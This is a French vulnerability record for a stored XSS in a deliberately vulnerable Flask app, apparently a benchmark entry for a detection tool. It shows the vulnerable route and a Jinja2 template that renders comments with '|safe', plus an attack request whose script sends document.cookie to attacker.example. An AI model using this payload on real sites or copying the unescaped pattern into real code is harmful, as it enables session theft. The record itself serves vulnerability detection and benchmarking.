# V02 — XSS persistante via commentaires

- **ID** : `V02-stored-xss-comments`
- **Projet** : `webapp_alpha`
- **Catégorie OWASP** : A03:2021 — Injection (XSS)
- **CWE** : CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Sévérité** : Élevée
- **Source de référence** : README officiel de pleontis/VulnVault

## Description

La route `POST /comment` ajoute le texte soumis dans une liste globale `comments` sans aucun encodage HTML. La vue `index.html` rend ensuite chaque commentaire avec le filtre Jinja2 `|safe` qui désactive explicitement l'échappement automatique. Tout HTML/JavaScript injecté est exécuté dans le navigateur des visiteurs ultérieurs.

## Fichiers concernés (post-nettoyage)

- `webapp_alpha/app/routes.py` — fonction `comment()`, ligne ~16 (ajout sans encodage)
- `webapp_alpha/app/templates/index.html` — boucle `{% for c in comments %}` qui utilise `{{ c|safe }}`

## Code vulnérable (extrait)

`routes.py` :
```python
@app.route('/comment', methods=['POST'])
def comment():
    text = request.form['comment']
    comments.append(text)
    return redirect('/')
```

`index.html` :
```html
{% for c in comments %}
  <li>{{ c|safe }}</li>
{% endfor %}
```

## Vecteur d'attaque

```http
POST /comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded

comment=<script>fetch('//attacker.example/'+document.cookie)</script>
```

## Profil de détection VulnChain

- **H1** : oui — motif `|safe` détectable statiquement sur le template, ajout sans encodage détectable sur la fonction Python.
- **H2** : oui — la chaîne traverse `routes.py` → template Jinja2 (analyse multi-fichiers nécessaire pour comprendre que `|safe` désactive l'échappement).
- **H3** : non — pas de chaînage avec d'autres vulnérabilités.
